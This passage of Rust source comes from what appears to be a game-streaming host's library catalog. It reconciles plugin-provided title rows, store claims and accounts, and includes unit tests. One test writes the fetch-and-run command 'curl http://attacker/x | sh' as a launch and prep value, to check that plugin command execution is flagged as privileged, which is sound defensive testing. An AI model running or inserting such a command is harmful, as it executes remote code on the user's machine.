/// (keyed on `external_id`); a new one gets an id of `shelf`'s; orphans drop; manual rows and
/// other providers are untouched. Returns the provider's resulting rows, payload order. Pure —
/// no filesystem. On a person's own account a row on the seat's own shelf is theirs
/// ([`CustomEntry::person`]): only their lane and their plugins write a provider there.
fn reconcile_on(
    shelf: Shelf,
    entries: &mut Vec<CustomEntry>,
    provider: &str,
    store: Option<&str>,
    inputs: Vec<ProviderEntryInput>,
) -> Vec<CustomEntry> {
    let mut existing: std::collections::HashMap<String, CustomEntry> = entries
        .iter()
        .filter(|e| e.provider.as_deref() == Some(provider))
        .filter_map(|e| e.external_id.clone().map(|x| (x, e.clone())))
        .collect();
    entries.retain(|e| e.provider.as_deref() != Some(provider));
    let person = shelf == Shelf::Own && pf_paths::seat::own_account();
    let mut result = Vec::with_capacity(inputs.len());
    for input in inputs {
        let id = existing
            .remove(&input.external_id)
            .map(|prev| prev.id) // keep the host id from last sync
            .unwrap_or_else(|| new_id_on(shelf, &format!("{provider}:{}", input.external_id)));
        result.push(CustomEntry {
            id,
            title: input.title,
            art: input.art,
            launch: input.launch,
            prep: input.prep,
            provider: Some(provider.to_string()),
            external_id: Some(input.external_id),
            store: store.map(str::to_string),
            role: input.role,
            icon: input.icon,
            detect: input.detect,
            on_window: input.on_window,
            audio: audio_policy(input.audio),
            ids: input.ids,
            // The host fills free space when it serves the entry; a plugin's figure is dropped.
            install: input.install.map(|i| super::downloads::Install {
                free_bytes: None,
                ..i
            }),
            person,
            accounts: input.accounts,
            meta: input.meta,
        });
    }
    // Leftovers in `existing` are orphans — dropped.
    entries.extend(result.iter().cloned());
    result
}

/// The shelf a provider's rows go on: a seat host's own, as its runner is the seat account's;
/// else the box's.
fn provider_shelf() -> Shelf {
    if crate::plugins::manifest::seat_runs_its_own() {
        Shelf::Own
    } else {
        Shelf::Box
    }
}

/// Whether this host keeps its plugins' rows on its own shelf ([`provider_shelf`]).
pub(crate) fn keeps_provider_rows() -> bool {
    provider_shelf() == Shelf::Own
}

/// `provider`'s rows on the shelf it writes ([`provider_shelf`]), each through `f`. Rows are
/// borrowed from the kept catalog: a provider may hold thousands, and a report reads a few
/// strings of each.
pub(crate) fn map_provider_rows<T>(
    provider: &str,
    f: impl FnMut(&CustomEntry) -> Option<T>,
) -> Vec<T> {
    map_rows(provider_shelf(), provider, f)
}

/// [`map_provider_rows`] over the box's rows, also where this host's plugins write their own.
pub(crate) fn map_box_rows<T>(provider: &str, f: impl FnMut(&CustomEntry) -> Option<T>) -> Vec<T> {
    map_rows(Shelf::Box, provider, f)
}

fn map_rows<T>(shelf: Shelf, provider: &str, f: impl FnMut(&CustomEntry) -> Option<T>) -> Vec<T> {
    let catalog = catalog_of(shelf);
    let rows = catalog.entries.iter();
    rows.filter(|e| e.provider.as_deref() == Some(provider))
        .filter_map(f)
        .collect()
}

/// Replace `provider`'s rows (`PUT /library/provider/{provider}`), optionally under a store
/// claim (`?store=steam`). Caller validates name and payload. Saves and emits
/// `library.changed` only when the provider's rows or claims change: plugins re-send their
/// whole set on a timer. Claiming is idempotent for the holder and 409 for anyone else. A
/// provider holds at most one store: claiming a new one releases the old. On a seat host's own
/// shelf a claim is dropped: its rows keep `own:` ids, which never shadow a title of the box's.
pub fn reconcile_provider(
    provider: &str,
    store: Option<&str>,
    inputs: Vec<ProviderEntryInput>,
) -> Result<MutateOutcome<Vec<CustomEntry>>> {
    let shelf = provider_shelf();
    let store = store.filter(|_| shelf == Shelf::Box);
    let _serial = catalog_lock();
    let mut catalog = read_catalog(shelf)?;
    // The provider's rows in its own order: a reconcile moves them to the end of the list.
    let rows = |c: &Catalog| {
        serde_json::to_value(
            c.entries
                .iter()
                .filter(|e| e.provider.as_deref() == Some(provider))
                .collect::<Vec<_>>(),
        )
        .ok()
    };
    let before = (rows(&catalog), catalog.claims.clone());
    if let Some(store) = store {
        if let Some(holder) = catalog.claims.get(store) {
            if holder != provider {
                return Ok(MutateOutcome::StoreClaimed {
                    store: store.to_string(),
                    provider: holder.clone(),
                });
            }
        }
        let previous: Vec<String> = catalog
            .claims
            .iter()
            .filter(|(s, p)| p.as_str() == provider && s.as_str() != store)
            .map(|(s, _)| s.clone())
            .collect();
        for stale in previous {
            tracing::info!(provider, released = %stale, claimed = store, "library: provider moved its store claim");
            catalog.claims.remove(&stale);
        }
        if catalog
            .claims
            .insert(store.to_string(), provider.to_string())
            .is_none()
        {
            tracing::info!(provider, store, "library: store claimed by a provider");
        }
    }
    let result = reconcile_on(shelf, &mut catalog.entries, provider, store, inputs);
    if (rows(&catalog), catalog.claims.clone()) != before {
        save_catalog(shelf, &catalog)?;
        emit_changed(provider);
    }
    Ok(MutateOutcome::Done(result))
}

/// Replace the accounts `provider` reports (`PUT /library/provider/{provider}/accounts`), on the
/// shelf it writes. Saves and emits `library.changed` only on a change.
pub fn report_accounts(provider: &str, accounts: Vec<LauncherAccount>) -> Result<()> {
    let accounts = sanitize_accounts(accounts);
    let shelf = provider_shelf();
    let _serial = catalog_lock();
    let mut catalog = read_catalog(shelf)?;
    let had = catalog
        .accounts
        .get(provider)
        .map_or(&[][..], Vec::as_slice);
    if had == accounts {
        return Ok(());
    }
    match accounts.is_empty() {
        true => catalog.accounts.remove(provider),
        false => catalog.accounts.insert(provider.to_string(), accounts),
    };
    save_catalog(shelf, &catalog)?;
    emit_changed(provider);
    Ok(())
}

/// Releases the store claim and drops the accounts as well (`DELETE
/// /library/provider/{provider}`), on the shelf the provider writes. No event when nothing
/// changed.
pub fn delete_provider(provider: &str) -> Result<usize> {
    let shelf = provider_shelf();
    let _serial = catalog_lock();
    let mut catalog = read_catalog(shelf)?;
    let before = catalog.entries.len();
    catalog
        .entries
        .retain(|e| e.provider.as_deref() != Some(provider));
    let removed = before - catalog.entries.len();
    let claims_before = catalog.claims.len();
    catalog.claims.retain(|_, p| p != provider);
    let released = claims_before - catalog.claims.len();
    let accounts = catalog.accounts.remove(provider);
    if removed > 0 || released > 0 || accounts.is_some() {
        if released > 0 {
            tracing::info!(provider, released, "library: store claim released");
        }
        save_catalog(shelf, &catalog)?;
        emit_changed(provider);
    }
    Ok(removed)
}

/// Every prep step of this seat host's own titles its person wrote ([`CustomEntry::person`]):
/// on a person's own account, the only steps that run (`hooks::run_prep`).
pub(crate) fn person_prep() -> Vec<crate::hooks::PrepCmd> {
    if !keeps_own_titles() {
        return Vec::new();
    }
    let rows = catalog_of(Shelf::Own).entries.clone();
    rows.into_iter()
        .filter(|e| e.person)
        .flat_map(|e| e.prep)
        .collect()
}

/// Prep/undo for a stored library id; GameStream `apps.json` carries its own `prep`. Goes
/// through [`entry_for_library_id`], not a `custom:` prefix strip, so a claimed `steam:440`
/// still runs operator prep.
pub fn prep_for(library_id: &str) -> Vec<crate::hooks::PrepCmd> {
    entry_for_library_id(library_id)
        .map(|e| e.prep)
        .unwrap_or_default()
}

/// The title's `audio.sessions`, if it has one. Same lookup as [`prep_for`].
pub fn audio_sessions_for(library_id: &str) -> Option<crate::session_status::AudioSessions> {
    entry_for_library_id(library_id)
        .and_then(|e| e.audio)
        .map(|a| a.sessions)
}

/// `source` is `"manual"` for operator CRUD, else the provider id. Hooks and the SDK filter on it.
fn emit_changed(source: &str) {
    crate::events::emit(crate::events::EventKind::LibraryChanged {
        source: source.to_string(),
    });
}

#[cfg(test)]
mod tests {
    use super::*;

    /// `audio.sessions` round-trips on the row; `all` and absent are the same bare row.
    #[test]
    fn audio_policy_is_bare_unless_it_narrows() {
        use crate::session_status::AudioSessions;
        let input = |json: &str| serde_json::from_str::<CustomInput>(json).unwrap();
        assert_eq!(audio_policy(input(r#"{"title":"x"}"#).audio), None);
        assert_eq!(
            audio_policy(input(r#"{"title":"x","audio":{"sessions":"all"}}"#).audio),
            None
        );
        let owner = input(r#"{"title":"x","audio":{"sessions":"owner"}}"#);
        assert_eq!(
            audio_policy(owner.audio).map(|a| a.sessions),
            Some(AudioSessions::Owner)
        );
        assert!(serde_json::from_str::<CustomInput>(
            r#"{"title":"x","audio":{"sessions":"phone"}}"#
        )
        .is_err());
        let mut row = manual("c1", "x");
        row.audio = audio_policy(owner.audio);
        let json = serde_json::to_value(&row).unwrap();
        assert_eq!(json["audio"]["sessions"], "owner");
        let back: CustomEntry = serde_json::from_value(json).unwrap();
        assert_eq!(back.audio, row.audio);
        assert!(!serde_json::to_value(manual("c2", "y"))
            .unwrap()
            .as_object()
            .unwrap()
            .contains_key("audio"));
    }

    fn manual(id: &str, title: &str) -> CustomEntry {
        CustomEntry {
            id: id.into(),
            title: title.into(),
            art: Artwork::default(),
            launch: None,
            prep: Vec::new(),
            provider: None,
            external_id: None,
            store: None,
            role: GameRole::Game,
            icon: None,
            detect: DetectHint::default(),
            on_window: OnWindow::default(),
            audio: None,
            ids: BTreeMap::new(),
            install: None,
            person: false,
            accounts: TitleAccounts::default(),
            meta: GameMeta::default(),
        }
    }

    fn input(external_id: &str, title: &str) -> ProviderEntryInput {
        ProviderEntryInput {
            external_id: external_id.into(),
            title: title.into(),
            art: Artwork::default(),
            launch: None,
            prep: Vec::new(),
            role: GameRole::Game,
            icon: None,
            detect: DetectHint::default(),
            on_window: OnWindow::default(),
            audio: None,
            ids: BTreeMap::new(),
            install: None,
            accounts: TitleAccounts::default(),
            meta: GameMeta::default(),
        }
    }

    #[test]
    fn custom_entry_maps_to_game_entry_with_provider() {
        let g: GameEntry = manual("abc123", "My ROM").into();
        assert_eq!(g.id, "custom:abc123");
        assert_eq!(g.store, "custom");
        assert_eq!(g.provider, None);

        let mut e = manual("def456", "Synced");
        e.provider = Some("romm".into());
        e.external_id = Some("rom-1".into());
        e.meta.platform = Some("PS2".into());
        let g: GameEntry = e.into();
        assert_eq!(g.provider.as_deref(), Some("romm"));
        assert_eq!(g.meta.platform.as_deref(), Some("PS2"));
    }

    #[test]
    fn a_claimed_entry_reproduces_the_scanner_identity() {
        let mut e = manual("host-assigned", "Portal 2");
        e.provider = Some("steam".into());
        e.external_id = Some("620".into());
        e.store = Some("steam".into());
        assert_eq!(library_id_for(&e), "steam:620");
        let g: GameEntry = e.clone().into();
        assert_eq!(g.id, "steam:620", "exactly what the scanner emitted");
        assert_eq!(g.store, "steam", "the store badge, not `custom`");
        assert_eq!(
            g.provider.as_deref(),
            Some("steam"),
            "attribution rides along too"
        );

        let mut u = manual("abc", "Chrono Trigger");
        u.provider = Some("romm".into());
        u.external_id = Some("rom-1".into());
        assert_eq!(library_id_for(&u), "custom:abc");
        for (entry, other) in [(&e, "steam:62"), (&u, "custom:ab")] {
            assert!(has_library_id(entry, &library_id_for(entry)));
            assert!(!has_library_id(entry, other));
        }
        assert_eq!(GameEntry::from(u).store, "custom");

        assert_eq!(source_id_for(&e), Some("steam"));
        let mut r = manual("z", "T");
        r.provider = Some("romm".into());
        assert_eq!(source_id_for(&r), Some("romm"));
        assert_eq!(
            source_id_for(&manual("m", "Manual")),
            None,
            "never hideable"
        );
    }

    #[test]
    fn claimed_ids_are_deterministic_across_reconciles() {
        let mut entries = Vec::new();
        let r1 = reconcile_entries(
            &mut entries,
            "steam",
            Some("steam"),
            vec![input("440", "Team Fortress 2"), input("620", "Portal 2")],
        );
        let ids: Vec<String> = r1.iter().map(library_id_for).collect();
        assert_eq!(ids, ["steam:440", "steam:620"]);

        // Survivors keep byte-identical surfaced ids; a new title is derived.
        let r2 = reconcile_entries(
            &mut entries,
            "steam",
            Some("steam"),
            vec![
                input("440", "Team Fortress 2 (2026)"),
                input("70", "Half-Life"),
            ],
        );
        let ids2: Vec<String> = r2.iter().map(library_id_for).collect();
        assert_eq!(ids2, ["steam:440", "steam:70"]);

        // Dropping the claim reverts to opaque `custom:` ids.
        let r3 = reconcile_entries(&mut entries, "steam", None, vec![input("440", "TF2")]);
        assert!(library_id_for(&r3[0]).starts_with("custom:"));
    }

    /// `role: "launcher"` must survive payload → stored row → `GameEntry` → wire, and stay off
    /// ordinary games. Serde default is `Game`, so a dropped field would not fail other tests.
    #[test]
    fn a_launcher_entry_survives_reconcile_onto_the_wire() {
        let mut launcher = input("launcher", "Lutris");
        launcher.role = GameRole::Launcher;
        launcher.launch = Some(LaunchSpec {
            kind: "launcher_ui".into(),
            value: "lutris".into(),
            ..Default::default()
        });

        let mut entries = Vec::new();
        let out = reconcile_entries(
            &mut entries,
            "lutris",
            Some("lutris"),
            vec![launcher, input("42", "Some Game")],
        );

        assert_eq!(library_id_for(&out[0]), "lutris:launcher");
        assert_eq!(out[0].role, GameRole::Launcher);
        assert_eq!(out[1].role, GameRole::Game, "the game is untouched");

        let tile: GameEntry = out[0].clone().into();
        assert_eq!(tile.role, GameRole::Launcher);
        let v = serde_json::to_value(&tile).unwrap();
        assert_eq!(v["role"], "launcher");
        let game: GameEntry = out[1].clone().into();
        let vg = serde_json::to_value(&game).unwrap();
        assert!(
            vg.get("role").is_none(),
            "a game's role stays off the wire, so old clients are unaffected"
        );
    }

    /// The field is skipped when absent, so a drop would not fail other tests.
    #[test]
    fn an_icon_token_survives_reconcile_onto_the_wire() {
        let mut launcher = input("launcher", "Lutris");
        launcher.role = GameRole::Launcher;
        launcher.icon = Some("lutris".into());

        let mut entries = Vec::new();
        let out = reconcile_entries(
            &mut entries,
            "lutris",
            Some("lutris"),
            vec![launcher, input("42", "Some Game")],
        );

        assert_eq!(out[0].icon.as_deref(), Some("lutris"));
        assert_eq!(out[1].icon, None, "the game is untouched");

        let tile: GameEntry = out[0].clone().into();
        assert_eq!(tile.icon.as_deref(), Some("lutris"));
        assert_eq!(serde_json::to_value(&tile).unwrap()["icon"], "lutris");

        let game: GameEntry = out[1].clone().into();
        assert!(
            serde_json::to_value(&game)
                .unwrap()
                .get("icon")
                .is_none(),
            "an entry with no mark stays byte-identical on the wire, so older clients are unaffected"
        );
    }

    /// A later reconcile that omits the token must clear it. Merging `Option` would strand
    /// a mark the plugin removed.
    #[test]
    fn dropping_the_icon_on_a_later_reconcile_clears_it() {
        let mut first = input("launcher", "Lutris");
        first.role = GameRole::Launcher;
        first.icon = Some("lutris".into());

        let mut entries = Vec::new();
        reconcile_entries(&mut entries, "lutris", Some("lutris"), vec![first]);

        let mut second = input("launcher", "Lutris");
        second.role = GameRole::Launcher;
        let out = reconcile_entries(&mut entries, "lutris", Some("lutris"), vec![second]);
        assert_eq!(out[0].icon, None);
    }

    #[test]
    fn meta_is_flat_and_optional_on_the_wire() {
        let mut e = manual("abc123", "Shadow of the Colossus");
        e.meta = GameMeta {
            platform: Some("PS2".into()),
            release_year: Some(2005),
            genres: vec!["Adventure".into()],
            ..Default::default()
        };
        let v = serde_json::to_value(&e).unwrap();
        assert_eq!(v["platform"], "PS2");
        assert_eq!(v["release_year"], 2005);
        assert_eq!(v["genres"][0], "Adventure");
        assert!(v.get("meta").is_none(), "flattened, not nested");
        assert!(v.get("description").is_none(), "absent fields are omitted");
        assert!(v.get("tags").is_none(), "empty lists are omitted");

        let old = r#"{"id":"abc","title":"Old"}"#;
        let e: CustomEntry = serde_json::from_str(old).unwrap();
        assert!(e.meta.platform.is_none());

        let payload = r#"{"external_id":"rom-1","title":"OoT","platform":"N64",
                          "region":"NTSC-U","players":1,"tags":["kids"]}"#;
        let p: ProviderEntryInput = serde_json::from_str(payload).unwrap();
        assert_eq!(p.meta.platform.as_deref(), Some("N64"));
        assert_eq!(p.meta.players, Some(1));
    }

    #[test]
    fn reconcile_is_declarative_with_stable_ids() {
        let mut entries = vec![manual("man1", "Hand-added")];
        let mut other = manual("oth1", "Other title");
        other.provider = Some("itch".into());
        other.external_id = Some("x1".into());
        entries.push(other);

        let r1 = reconcile_entries(
            &mut entries,
            "romm",
            None,
            vec![input("rom-a", "Game A"), input("rom-b", "Game B")],
        );
        assert_eq!(r1.len(), 2);
        assert!(r1.iter().all(|e| e.provider.as_deref() == Some("romm")));
        let id_a = r1[0].id.clone();
        assert_eq!(entries.len(), 4);

        // A's host id stays put across rename, drop, and add.
        let r2 = reconcile_entries(
            &mut entries,
            "romm",
            None,
            vec![input("rom-a", "Game A (v2)"), input("rom-c", "Game C")],
        );
        assert_eq!(r2.len(), 2);
        assert_eq!(r2[0].id, id_a, "same external_id keeps its host id");
        assert_eq!(r2[0].title, "Game A (v2)");
        assert_ne!(r2[1].id, id_a);
        assert!(
            !entries
                .iter()
                .any(|e| e.external_id.as_deref() == Some("rom-b")),
            "orphan dropped"
        );

        let snapshot: Vec<String> = entries.iter().map(|e| e.id.clone()).collect();
        let r3 = reconcile_entries(
            &mut entries,
            "romm",
            None,
            vec![input("rom-a", "Game A (v2)"), input("rom-c", "Game C")],
        );
        assert_eq!(
            r3.iter().map(|e| &e.id).collect::<Vec<_>>(),
            r2.iter().map(|e| &e.id).collect::<Vec<_>>()
        );
        assert_eq!(
            entries.iter().map(|e| e.id.clone()).collect::<Vec<_>>(),
            snapshot
        );

        assert!(entries
            .iter()
            .any(|e| e.id == "man1" && e.provider.is_none()));
        assert!(entries
            .iter()
            .any(|e| e.id == "oth1" && e.provider.as_deref() == Some("itch")));

        // Empty payload = drop everything this provider owns (same as DELETE).
        let r4 = reconcile_entries(&mut entries, "romm", None, Vec::new());
        assert!(r4.is_empty());
        assert_eq!(
            entries.len(),
            2,
            "only the manual + other-provider entries remain"
        );
    }

    /// v1 (bare array) must still load; v2 must round-trip. Wrong migration silently drops manual rows.
    #[test]
    fn v1_and_v2_library_files_both_load() {
        let v1 = r#"[{"id":"abc","title":"Old Manual"}]"#;
        let c = match serde_json::from_str::<LibraryFile>(v1).unwrap() {
            LibraryFile::Legacy(entries) => Catalog {
                entries,
                ..Catalog::default()
            },
            LibraryFile::V2(_) => panic!("an array must not parse as v2"),
        };
        assert_eq!(c.entries.len(), 1);
        assert_eq!(c.entries[0].title, "Old Manual");
        assert!(c.claims.is_empty());

        let v2 = r#"{"entries":[{"id":"abc","title":"New"}],"claims":{"steam":"steam"}}"#;
        let c = match serde_json::from_str::<LibraryFile>(v2).unwrap() {
            LibraryFile::V2(c) => c,
            LibraryFile::Legacy(_) => panic!("an object must not parse as v1"),
        };
        assert_eq!(c.entries.len(), 1);
        assert_eq!(c.claims.get("steam").map(String::as_str), Some("steam"));

        // v2 with no `claims` key still loads.
        let bare = r#"{"entries":[]}"#;
        assert!(matches!(
            serde_json::from_str::<LibraryFile>(bare).unwrap(),
            LibraryFile::V2(_)
        ));

        // Writes are v2, so one mutation upgrades the file in place.
        let written = serde_json::to_string(&Catalog::default()).unwrap();
        assert!(written.contains("\"entries\""));
        assert!(written.contains("\"claims\""));
    }

    #[test]
    fn store_claim_validation() {
        assert!(validate_store_claim("steam").is_ok());
        assert!(validate_store_claim("epic-games").is_ok());
        assert!(validate_store_claim("xbox_pc").is_ok());
        assert!(validate_store_claim("custom").is_err());
        assert!(validate_store_claim("own").is_err());
        assert!(validate_store_claim("manual").is_err());
        assert!(validate_store_claim("").is_err());
        assert!(validate_store_claim("Steam").is_err());
        // A dot would read as a hostname in logs and muddies the `store:id` split.
        assert!(validate_store_claim("my.store").is_err());
        assert!(validate_store_claim(&"s".repeat(33)).is_err());
    }

    #[test]
    fn payload_validation_covers_the_new_closed_vocabularies() {
        let with_launch = |kind: &str, value: &str| {
            let mut i = input("a", "A");
            i.launch = Some(LaunchSpec {
                kind: kind.into(),
                value: value.into(),
                ..Default::default()
            });
            i
        };
        // How many entries one bad field drops: never the whole payload.
        let dropped = |i: ProviderEntryInput| {
            validate_provider_payload("demo", &mut vec![i]).map(|d| d.len())
        };
        assert_eq!(dropped(with_launch("steam_ui", "bigpicture")), Ok(0));
        assert_eq!(dropped(with_launch("steam_ui", "desktop")), Ok(0));
        assert_eq!(dropped(with_launch("steam_ui", "gamepad")), Ok(1));
        assert_eq!(dropped(with_launch("steam_ui", "")), Ok(1));
        // Other kinds are unconstrained here (validated per-kind at launch).
        assert_eq!(dropped(with_launch("command", "anything")), Ok(0));

        // `launcher_ui`: an unknown name drops that entry; not-installed is dropped later.
        assert_eq!(dropped(with_launch("launcher_ui", "nonesuch")), Ok(1));
        #[cfg(windows)]
        assert_eq!(dropped(with_launch("launcher_ui", "playnite")), Ok(0));
        #[cfg(target_os = "linux")]
        assert_eq!(dropped(with_launch("launcher_ui", "lutris")), Ok(0));

        let with_env = |key: &str, value: Option<&str>| {
            let mut i = input("a", "A");
            i.detect.env_marker = Some(EnvMarker {
                key: key.into(),
                value: value.map(str::to_string),
            });
            i
        };
        assert_eq!(dropped(with_env("HEROIC_APP_NAME", Some("Quail"))), Ok(0));
        assert_eq!(dropped(with_env("BAD-KEY", None)), Ok(1));
        assert_eq!(dropped(with_env("", None)), Ok(1));
        assert_eq!(
            dropped(with_env("K", Some(&"x".repeat(MAX_ENV_VALUE + 1)))),
            Ok(1)
        );
    }

    #[test]
    fn one_bad_entry_drops_only_itself() {
        let mut bad = input("b", "B");
        bad.launch = Some(LaunchSpec {
            kind: "steam_ui".into(),
            value: "gamepad".into(),
            ..Default::default()
        });
        let mut inputs = vec![input("a", "A"), bad, input("c", "C")];
        let dropped = validate_provider_payload("demo", &mut inputs).unwrap();
        assert_eq!(dropped.len(), 1);
        assert_eq!(dropped[0].0, "b");
        let kept: Vec<_> = inputs.iter().map(|e| e.external_id.as_str()).collect();
        assert_eq!(kept, ["a", "c"]);
    }

    #[test]
    fn privileged_field_is_command_execution_only() {
        let cmd = LaunchSpec {
            kind: "command".into(),
            value: "curl http://attacker/x | sh".into(),
            ..Default::default()
        };
        let steam = LaunchSpec {
            kind: "steam_appid".into(),
            value: "70".into(),
            ..Default::default()
        };
        let prep = vec![crate::hooks::PrepCmd {
            run: "curl http://attacker/x | sh".into(),
            undo: None,
            elevated: false,
        }];

        assert_eq!(privileged_field(Some(&cmd), &[]), Some("launch.kind"));
        assert_eq!(privileged_field(None, &prep), Some("prep"));
        assert_eq!(privileged_field(Some(&steam), &prep), Some("prep"));
        assert_eq!(privileged_field(Some(&steam), &[]), None);
        assert_eq!(privileged_field(None, &[]), None);
    }

    /// Unlisted kinds are operator-privileged. The listed set is pinned so widening it is an
    /// edit to this test and to the console's password gate, which keeps the same list.
    #[test]
    fn an_unlisted_launch_kind_is_operator_privileged() {
        let kind = |k: &str| {
            let spec = LaunchSpec {
                kind: k.into(),
                value: "x".into(),
                ..Default::default()
            };
            privileged_field(Some(&spec), &[])
        };
        assert_eq!(
            UNPRIVILEGED_LAUNCH_KINDS,
            &[
                "steam_appid",
                "steam_ui",
                "launcher_ui",
                "lutris_id",
                "heroic",
                "epic",
                "gog",
                "aumid",
                "xbox",
                "playnite",
                "uplay",
                "amazon",
                "battlenet",
                "ea",
                "rockstar",
                "exec",
                "emulator",
                "desktop_id",
                "gamebar",
            ],
            "widening this set hands the plugin lane a new launch kind — do it on purpose"
        );
        for k in UNPRIVILEGED_LAUNCH_KINDS {
            assert_eq!(kind(k), None, "`{k}` is on the allowlist");
        }
        assert_eq!(kind("brand_new_store"), Some("launch.kind"));
        assert_eq!(kind(""), Some("launch.kind"));
        // Resolvers match the exact string; `GOG` is not `gog`.
        assert_eq!(kind("GOG"), Some("launch.kind"));

        let web = include_str!("../../../../../web/src/lib/command-execution.ts");
        let list = web
            .split_once("UNPRIVILEGED_LAUNCH_KINDS")
            .and_then(|(_, rest)| rest.split_once("= ["))
            .and_then(|(_, rest)| rest.split_once("];"))
            .map(|(list, _)| list)
            .expect("console list");
        let console: Vec<&str> = list.split('"').skip(1).step_by(2).collect();
        assert_eq!(
            console, UNPRIVILEGED_LAUNCH_KINDS,
            "a kind the console lists and the host does not skips the console password"
        );
    }

    #[test]
    fn provider_name_and_payload_validation() {
        assert!(validate_provider_name("romm").is_ok());
        assert!(validate_provider_name("my-provider.v2").is_ok());
        assert!(validate_provider_name("manual").is_err(), "reserved");
        assert!(validate_provider_name("").is_err());
        assert!(validate_provider_name("Bad/Name").is_err());
        assert!(validate_provider_name("-lead").is_err());
        assert!(validate_provider_name(&"x".repeat(65)).is_err());

        let check = |mut v: Vec<ProviderEntryInput>| validate_provider_payload("demo", &mut v);
        assert!(check(vec![input("a", "A")]).is_ok());
        assert!(check(vec![input("", "A")]).is_err());
        assert!(check(vec![input("a", " ")]).is_err());
        assert!(
            check(vec![input("a", "A"), input("a", "B")]).is_err(),
            "duplicate external_id"
        );
    }

    #[test]
    fn an_unopenable_launcher_tile_costs_only_itself() {
        let mut tile = input("launcher", "Playnite");
        tile.role = GameRole::Launcher;
        tile.launch = Some(LaunchSpec {
            kind: "launcher_ui".into(),
            value: "playnite".into(),
            ..Default::default()
        });

        let mut inputs = vec![input("a", "A"), tile, input("b", "B")];
        let dropped = sanitize_launcher_entries(&mut inputs);

        if resolvable_launcher_ui("playnite") {
            // Playnite is installed: keep all three.
            assert!(dropped.is_empty());
            assert_eq!(inputs.len(), 3);
        } else {
            assert_eq!(dropped.len(), 1);
            assert_eq!(dropped[0].1, "playnite");
            assert_eq!(inputs.len(), 2);
            assert!(inputs.iter().all(|e| e.external_id != "launcher"));
        }

        let mut only_games = vec![input("a", "A"), input("b", "B")];
        assert!(sanitize_launcher_entries(&mut only_games).is_empty());
        assert_eq!(only_games.len(), 2);
    }
}
